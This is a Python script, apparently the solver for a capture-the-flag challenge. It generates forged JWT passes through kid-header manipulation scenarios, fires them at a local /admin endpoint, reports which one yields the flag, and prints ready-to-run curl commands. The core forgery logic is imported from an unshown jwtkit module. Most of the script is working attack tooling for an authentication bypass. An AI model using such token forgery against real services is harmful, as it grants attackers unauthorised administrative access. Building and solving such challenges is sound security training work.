#!/usr/bin/env python3
"""
Ready-made passes, for testing by hand.

Prints one pass per scenario so every rejection message can be watched by eye in
a browser, a proxy, or curl -- plus the default pass the server issues, and the
forged pass that opens the Editor's Desk.

    python3 solver/tokens.py                    # labelled list + live results
    python3 solver/tokens.py --format curl      # ready-to-run curl commands
    python3 solver/tokens.py --format json      # label -> token
    python3 solver/tokens.py --only ostype      # one scenario
    T=$(python3 solver/tokens.py --only ostype --raw)   # just the token

Putting one to work:

    curl -s -H "Authorization: Bearer $T" http://localhost:5000/admin
    curl -s -b "keyring_token=$T"          http://localhost:5000/admin
    http://localhost:5000/admin?token=$T
"""

from __future__ import annotations

import argparse
import json
import sys

from jwtkit import (
    BOLD,
    DEFAULT_HOSTNAME,
    DIM,
    EDITOR_CLAIMS,
    GREEN,
    READER_CLAIMS,
    RED,
    RESET,
    body_json,
    decode_token,
    extract_flag,
    http,
    reader_pass,
    scenarios,
    token_for,
)

COOKIE = "keyring_token"


def probe(base: str, token: str):
    """(status, result) for one pass against the desk."""
    status, text = http(f"{base}/admin", token=token)
    if status == 200:
        return status, extract_flag(text) or "accepted"
    debug = body_json(text).get("debug", {})
    return status, debug.get("reason") or body_json(text).get("error", "")


def main() -> int:
    parser = argparse.ArgumentParser(description="generate passes for manual testing")
    parser.add_argument("--url", default="http://localhost:5000", help="target base URL")
    parser.add_argument("--name", default="reader", help="name for the register")
    parser.add_argument("--hostname", default=DEFAULT_HOSTNAME, help="container hostname")
    parser.add_argument(
        "--role",
        choices=("editor", "reader"),
        default="editor",
        help="role the forged passes claim (default: editor)",
    )
    parser.add_argument("--only", help="only scenarios whose label contains this text")
    parser.add_argument("--format", choices=("list", "curl", "json"), default="list")
    parser.add_argument("--raw", action="store_true", help="print only the tokens, one per line")
    parser.add_argument("--run", dest="run", action="store_true", default=None,
                        help="hit /admin with each pass and show the result")
    parser.add_argument("--no-run", dest="run", action="store_false",
                        help="only generate, do not contact the server")
    args = parser.parse_args()

    base = args.url.rstrip("/")
    claims = EDITOR_CLAIMS if args.role == "editor" else READER_CLAIMS

    entries = []

    # The default: whatever the server hands out for a name.
    status, default_token, text = reader_pass(base, args.name)
    if status == 200 and default_token:
        header, payload = decode_token(default_token)
        entries.append(
            {
                "label": f"default pass (POST /login as {args.name})",
                "note": f"role={payload.get('role')} kid={header.get('kid')} (this one expires)",
                "token": default_token,
                "accepted": False,
            }
        )
    elif args.format == "list" and not args.raw:
        print(f"{RED}could not fetch a default pass (HTTP {status}): {text.strip()}{RESET}")
        print(f"{DIM}generating the forged passes anyway{RESET}")

    for scenario in scenarios(args.hostname):
        entries.append(
            {
                "label": scenario["label"],
                "note": "" if scenario["kid"] is not None else "kid is JSON null",
                "token": token_for(scenario, claims),
                "accepted": scenario.get("accepted", False),
            }
        )

    # One filter for everything, including the default pass, so `--only ostype
    # --raw` yields exactly one line.
    if args.only:
        entries = [entry for entry in entries if args.only.lower() in entry["label"].lower()]

    # Optionally show what each one actually does.
    if args.run is None:
        args.run = True
    if args.run and entries:
        for entry in entries:
            entry["status"], entry["result"] = probe(base, entry["token"])

    if args.raw:
        for entry in entries:
            print(entry["token"])
        return 0

    if args.format == "curl":
        print(f"# target: {base}   (role claimed by the forged passes: {claims['role']})")
        for entry in entries:
            if entry.get("result"):
                print(f"# {entry['label']} -> {entry['status']} {entry['result']}")
            else:
                print(f"# {entry['label']}")
            print(f"curl -s -H 'Authorization: Bearer {entry['token']}' {base}/admin")
            print()
        return 0

    if args.format == "json":
        print(
            json.dumps(
                {
                    entry["label"]: {
                        "token": entry["token"],
                        "status": entry.get("status"),
                        "result": entry.get("result"),
                    }
                    for entry in entries
                },
                indent=2,
            )
        )
        return 0

    # list
    print(f"{BOLD}target:{RESET} {base}")
    print(f"{BOLD}forged passes claim:{RESET} role={claims['role']}")
    print(f"{BOLD}use one:{RESET}")
    print(f"  curl -s -H 'Authorization: Bearer <token>' {base}/admin")
    print(f"  curl -s -b '{COOKIE}=<token>' {base}/admin")
    print(f"  {base}/admin?token=<token>")
    print()

    width = len(str(len(entries)))
    for index, entry in enumerate(entries, start=1):
        tag = f"{GREEN}<-- flag{RESET}" if entry["accepted"] and entry.get("status") == 200 else ""
        if entry["accepted"] and entry.get("status") != 200:
            tag = f"{RED}<-- expected to be accepted!{RESET}"
        line = f"{BOLD}[{index:>{width}}] {entry['label']}{RESET}"
        if tag:
            line += f" {tag}"
        print(line)
        if entry["note"]:
            print(f"     {DIM}{entry['note']}{RESET}")
        if entry.get("result"):
            colour = GREEN if entry.get("status") == 200 else ""
            reset = RESET if colour else ""
            print(f"     result : {colour}{entry['status']} {entry['result']}{reset}")
        print(f"     token  : {entry['token']}")
        print()

    return 0


if __name__ == "__main__":
    sys.exit(main())
